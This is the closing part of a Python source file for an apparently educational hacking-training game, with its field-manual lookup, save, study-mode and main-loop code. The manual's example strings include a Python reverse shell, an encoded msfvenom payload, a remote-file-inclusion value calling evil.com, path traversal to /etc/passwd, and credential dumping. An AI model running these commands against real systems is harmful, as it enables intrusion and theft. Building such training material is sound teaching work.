    "impacket-GetNPUsers": ("Requests AS-REP hashes for accounts without Kerberos pre-auth (AS-REP roasting).", "impacket-GetNPUsers corp.local/ -dc-ip 192.168.1.122 -usersfile users.txt -no-pass"),
    "impacket-GetUserSPNs": ("Requests service tickets for SPN accounts (Kerberoasting).", "impacket-GetUserSPNs corp.local/jsmith:Winter2024 -dc-ip 192.168.1.123 -request"),
    "impacket-mssqlclient": ("Connects to Microsoft SQL Server to run queries.", "impacket-mssqlclient sa:'Password1'@192.168.1.142 -windows-auth"),
    "impacket-psexec": ("Gets a SYSTEM shell over SMB using the PsExec technique.", "impacket-psexec corp.local/administrator:'P@ssw0rd!'@192.168.1.125"),
    "impacket-secretsdump": ("Dumps account hashes (SAM/NTDS) locally or remotely.", "impacket-secretsdump corp.local/administrator:'P@ssw0rd!'@192.168.1.124"),
    "impacket-smbserver": ("Stands up a quick SMB share, handy for file transfer.", "impacket-smbserver share . -smb2support"),
    "Invoke-UserHunter": ("PowerView function that finds where domain users are logged in.", "Invoke-UserHunter"),
    "jd-gui": ("Decompiler GUI for Java .class files.", "jd-gui target.class"),
    "john": ("John the Ripper password cracker. --wordlist and --rules; --show prints cracked results.", "john --wordlist=wordlist.txt hash.txt"),
    "jxplorer": ("Graphical LDAP browser.", "jxplorer -l 'ldap://192.168.1.66' -u 'cn=admin,dc=example,dc=com' -p 'password'"),
    "kerbrute": ("Fast Kerberos pre-auth user enumeration and password spraying.", "kerbrute userenum -d corp.local --dc 192.168.1.121 users.txt"),
    "ldapsearch": ("Queries LDAP/Active Directory. -x simple bind, -b search base.", "ldapsearch -x -h 192.168.1.15 -b \"dc=milosilo,dc=com\""),
    "ls": ("Lists directory contents.", "ls /secret"),
    "masscan": ("Very fast internet-scale port scanner. Use --rate to cap packets/sec and -p for the port range.", "masscan 192.168.1.0/24 -p1-65535 --rate 1000"),
    "msfconsole": ("The Metasploit Framework console.", "msfconsole -q -x 'use exploit/multi/http/wp_cve_2021_1234; set RHOSTS 192.168.1.41; run'"),
    "msfvenom": ("Generates and encodes Metasploit payloads. -p payload, -f format, -e encoder.", "msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.23 LPORT=4444 -f exe -e x86/shikata_ga_nai -i 15 -o payload.exe"),
    "nano": ("Terminal text editor.", "nano clickjacking.html"),
    "nbtscan": ("Scans a range for NetBIOS name information.", "nbtscan 192.168.1.5"),
    "nc": ("Netcat: raw TCP/UDP connections and listeners. -lvnp opens a listener.", "nc -lvnp 4444"),
    "nikto": ("Web server vulnerability scanner. -h/-host sets the target.", "nikto -h http://192.168.1.10/upload.php"),
    "nmap": ("Network port and service scanner. Flags: -sS SYN scan, -sV versions, -O OS detect, -p ports, -f fragment, --script run NSE scripts.", "nmap -sS 192.168.1.1"),
    "onesixtyone": ("Fast SNMP community-string guesser.", "onesixtyone -c community.txt 192.168.1.113"),
    "page=../../../../../etc/passwd": ("Security tool used in this mission. Tap other missions to see it in context.", "page=../../../../../etc/passwd"),
    "page=http://evil.com/shell.php": ("Security tool used in this mission. Tap other missions to see it in context.", "page=http://evil.com/shell.php"),
    "pattern_create.rb": ("Metasploit helper that makes a cyclic pattern for buffer-overflow offset finding.", "pattern_create.rb 200"),
    "procmon": ("Security tool used in this mission. Tap other missions to see it in context.", "procmon"),
    "proxychains": ("Forces another tool's traffic through a SOCKS/HTTP proxy.", "proxychains nmap -sT -Pn 10.10.10.5"),
    "psexec.py": ("Impacket remote-execution tool over SMB.", "psexec.py administrator@192.168.1.6"),
    "python": ("Runs Python scripts and one-liners.", "python -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect((\"192.168.1.13\",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); p=subprocess.call([\"/bin/sh\",\"-i\"]);'"),
    "python3": ("Runs Python; 'http.server' hosts the current directory over HTTP.", "python3 iot_exploit.py 192.168.1.25"),
    "responder": ("Answers LLMNR/NBT-NS/mDNS to capture NetNTLM hashes on a LAN.", "responder -I eth0"),
    "rpcclient": ("MS-RPC client. 'enumdomusers' lists domain accounts over a null session.", "rpcclient -U '' -N 192.168.1.110 -c enumdomusers"),
    "run": ("Metasploit/Meterpreter command to run a post module.", "run post/windows/gather/enum_chrome"),
    "sc": ("Windows service control CLI.", "sc config unquotedsvc binPath= C:\\evil.exe"),
    "scapy": ("Python library/CLI for crafting and sending custom packets.", "scapy"),
    "scp": ("Copies files over SSH.", "scp user@192.168.1.16:/usr/milo/web.conf /usr/kali/web.conf"),
    "search": ("Metasploit command to search modules.", "search type:exploit"),
    "searchsploit": ("Searches the local Exploit-DB copy for public exploits.", "searchsploit apache 2.2"),
    "send(IP(dst=192.168.1.83)/ICMP())": ("Security tool used in this mission. Tap other missions to see it in context.", "send(IP(dst='192.168.1.83')/ICMP())"),
    "setoolkit": ("Social-Engineer Toolkit for phishing simulations.", "setoolkit"),
    "showmount": ("Lists NFS exports offered by a host. -e shows the export list.", "showmount -e 192.168.1.111"),
    "smbclient": ("FTP-like client for SMB shares. -L lists shares, -N uses a null session.", "smbclient -L //192.168.1.108 -N"),
    "smbmap": ("Shows SMB share access and read/write permissions for a user.", "smbmap -H 192.168.1.109 -u guest -p ''"),
    "smtp-user-enum": ("Guesses valid mail users via SMTP VRFY/EXPN/RCPT. -M picks the method.", "smtp-user-enum -M VRFY -U users.txt -t 192.168.1.112"),
    "snmpwalk": ("Walks an SNMP tree. -c sets the community string, -v the version.", "snmpwalk -v2c -c public 192.168.1.44"),
    "socat": ("Flexible relay for building TCP/UDP forwards and tunnels.", "socat TCP-LISTEN:8080,fork TCP:10.10.10.5:80"),
    "sqlmap": ("Automates SQL injection discovery and exploitation. --dbs lists databases, --dump extracts data, --tamper evades filters.", "sqlmap -u 'http://192.168.1.38/vuln_page.php?id=1' --dump"),
    "ssh": ("Secure shell. -L/-R/-D set up local, remote and dynamic tunnels.", "ssh -i ~/.ssh/id_rsa kali@192.168.1.9"),
    "strings": ("Prints printable strings from a binary.", "strings capture.pcap | grep 'password'"),
    "subjack": ("Checks subdomains for takeover conditions.", "subjack -w subdomains.txt -t 100 -o results.txt -ssl"),
    "sudo": ("Runs a command as another user. 'sudo -l' lists what you're allowed to run.", "sudo -l"),
    "tcpdump": ("Command-line packet capture. -i interface, -w writes a pcap.", "tcpdump -i eth0 -w capture.pcap"),
    "unshadow": ("Combines /etc/passwd and /etc/shadow into a John-crackable file.", "unshadow /etc/passwd /etc/shadow > unshadowed.txt"),
    "use": ("Metasploit command to select a module.", "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST 192.168.1.22; run"),
    "whatweb": ("Fingerprints web technologies (server, CMS, frameworks).", "whatweb 192.168.1.117"),
    "winpeas.exe": ("Enumerates Windows privilege-escalation opportunities.", "winpeas.exe"),
    "wireshark": ("Graphical packet capture and analysis.", "wireshark"),
    "wmic": ("Windows management CLI for querying services and system info.", "wmic service get name,displayname,pathname"),
    "wpscan": ("WordPress security scanner. --enumerate u lists users.", "wpscan --url http://192.168.1.41"),
    "xfreerdp": ("RDP client. /u /p /v set user, password and target.", "xfreerdp /u:administrator /p:'P@ssw0rd!' /v:192.168.1.144"),
    "ysoserial": ("Generates Java deserialization payloads.", "ysoserial -g CommonsCollections5 -o raw 'nc 192.168.1.88 4444'"),
    "zip2john": ("Extracts a crackable hash from a password-protected ZIP.", "zip2john secret.zip > zip.hash"),
}

def run_field_manual():
    """Look up any tool: what it is, and an example from the game. Does not affect your save."""
    builtins.print(Fore.MAGENTA + "\n=== FIELD MANUAL ===" + Style.RESET_ALL)
    builtins.print("Type a tool name to read it, 'list' to list every tool, or 'q' to go back.")
    names = sorted(FIELD_MANUAL, key=str.lower)
    while True:
        q = input("manual> ").strip()
        if q.lower() in ("q", "quit", "exit", ""):
            break
        if q.lower() == "list":
            builtins.print(", ".join(names))
            continue
        key = q if q in FIELD_MANUAL else None
        if key is None:
            m = [n for n in names if n.lower() == q.lower()] or [n for n in names if n.lower().startswith(q.lower())]
            if not m:
                builtins.print(Fore.RED + "No manual entry for that. Type 'list' to see tools." + Style.RESET_ALL)
                continue
            key = m[0]
        desc, ex = FIELD_MANUAL[key]
        builtins.print(Fore.GREEN + key + Style.RESET_ALL + " - " + desc)
        if ex:
            builtins.print(Fore.CYAN + "  example: " + ex + Style.RESET_ALL)


SAVE_FILE = "game_save.txt"

def save_progress(current_level):
    # Saves level and points so points survive a restart. Never called in study mode.
    with open(SAVE_FILE, "w") as f:
        f.write(f"{current_level},{points}")

def load_progress():
    global points
    if os.path.exists(SAVE_FILE):
        try:
            with open(SAVE_FILE, "r") as f:
                parts = f.read().strip().split(",")
            level = int(parts[0])
            points = int(parts[1]) if len(parts) > 1 else level
            return level
        except (ValueError, IndexError):
            builtins.print("Save file was unreadable; starting fresh.")
    points = 0
    return 0

def reset_game():
    global points, current_level
    if os.path.exists(SAVE_FILE):
        os.remove(SAVE_FILE)
    points = 0
    current_level = 0
    builtins.print("Progress reset.")

def run_study_mode(host_functions):
    """Practice any host without touching the saved game or your points."""
    global study_mode, points
    saved_points = points
    study_mode = True
    builtins.print(Fore.MAGENTA + "\n=== STUDY MODE ===" + Style.RESET_ALL)
    builtins.print("Wrong answers show the correct command and why. Your saved game is not changed.")
    try:
        while True:
            pick = input(f"Host number to study (1-{len(host_functions)}), or 'q' to go back: ").strip().lower()
            if pick in ("q", "quit", "exit", ""):
                break
            if not pick.isdigit() or not 1 <= int(pick) <= len(host_functions):
                builtins.print("Pick a number in range.")
                continue
            host_functions[int(pick) - 1]()
            builtins.print(Fore.GREEN + "Host studied. Pick another or 'q'." + Style.RESET_ALL)
    finally:
        study_mode = False
        points = saved_points

# Main function to run the game
def main():
    global current_level

    host_functions = [
    host_one, host_two, host_three, host_four, host_five,
    host_six, host_seven, host_eight, host_nine, host_ten,
    host_eleven, host_twelve, host_thirteen, host_fourteen, host_fifteen,
    host_sixteen, host_seventeen, host_eighteen, host_nineteen, host_twenty,
    host_twenty_one, host_twenty_two, host_twenty_three, host_twenty_four, host_twenty_five,
    host_twenty_six, host_twenty_seven, host_twenty_eight, host_twenty_nine, host_thirty,
    host_thirty_one, host_thirty_two, host_thirty_three, host_thirty_four, host_thirty_five,
    host_thirty_six, host_thirty_seven, host_thirty_eight, host_thirty_nine, host_forty,
    host_forty_one, host_forty_two, host_forty_three, host_forty_four, host_forty_five,
    host_forty_six, host_forty_seven, host_forty_eight, host_forty_nine, host_fifty,
    host_fifty_one, host_fifty_two, host_fifty_three, host_fifty_four, host_fifty_five,
    host_fifty_six, host_fifty_seven, host_fifty_eight, host_fifty_nine, host_sixty,
    host_sixty_one, host_sixty_two, host_sixty_three, host_sixty_four, host_sixty_five,
    host_sixty_six, host_sixty_seven, host_sixty_eight, host_sixty_nine, host_seventy,
    host_seventy_one, host_seventy_two, host_seventy_three, host_seventy_four, host_seventy_five,
    host_seventy_six, host_seventy_seven, host_seventy_eight, host_seventy_nine, host_eighty,
    host_eighty_one, host_eighty_two, host_eighty_three, host_eighty_four, host_eighty_five,
    host_eighty_six, host_eighty_seven, host_eighty_eight, host_eighty_nine, host_ninety,
    host_ninety_one, host_ninety_two, host_ninety_three, host_ninety_four, host_ninety_five,
    host_ninety_six, host_ninety_seven, host_ninety_eight, host_ninety_nine, host_one_hundred,
    # Bonus hosts: these were hidden before because duplicate function names overwrote them.
    bonus_host_five, bonus_host_six, bonus_host_seven,
    host_104, host_105, host_106, host_107, host_108,
    host_109, host_110, host_111, host_112, host_113,
    host_114, host_115, host_116, host_117, host_118,
    host_119, host_120, host_121, host_122, host_123,
    host_124, host_125, host_126, host_127, host_128,
    host_129, host_130, host_131, host_132, host_133,
    host_134, host_135, host_136, host_137, host_138,
    host_139, host_140, host_141, host_142, host_143,
    host_144,
]

    display_title_screen()
    current_level = load_progress()

    while True:
        builtins.print("Current Host:", min(current_level + 1, len(host_functions)), "of", len(host_functions))
        builtins.print("Points:", points)
        builtins.print(Fore.CYAN + "========================================================================" + Style.RESET_ALL)
        choice = input("Press Enter to play, 'study' for study mode, 'manual' for the field manual, 'reset' to reset, or 'quit': ").strip().lower()
        if choice == "study":
            run_study_mode(host_functions)
            continue
        if choice == "manual":
            run_field_manual()
            continue
        if choice == "reset":
            confirm = input("This erases your saved progress. Type 'yes' to confirm: ").strip().lower()
            if confirm == "yes":
                reset_game()
            continue
        if choice in ("quit", "exit", "q"):
            return
        break

    while current_level < len(host_functions):
        builtins.print(f"Starting Host {current_level + 1}")
        host_functions[current_level]()
        current_level += 1
        save_progress(current_level)
    builtins.print(Fore.CYAN + f"All hosts cleared! Final points: {points}" + Style.RESET_ALL)

# Run the game
if __name__ == "__main__":
    main()
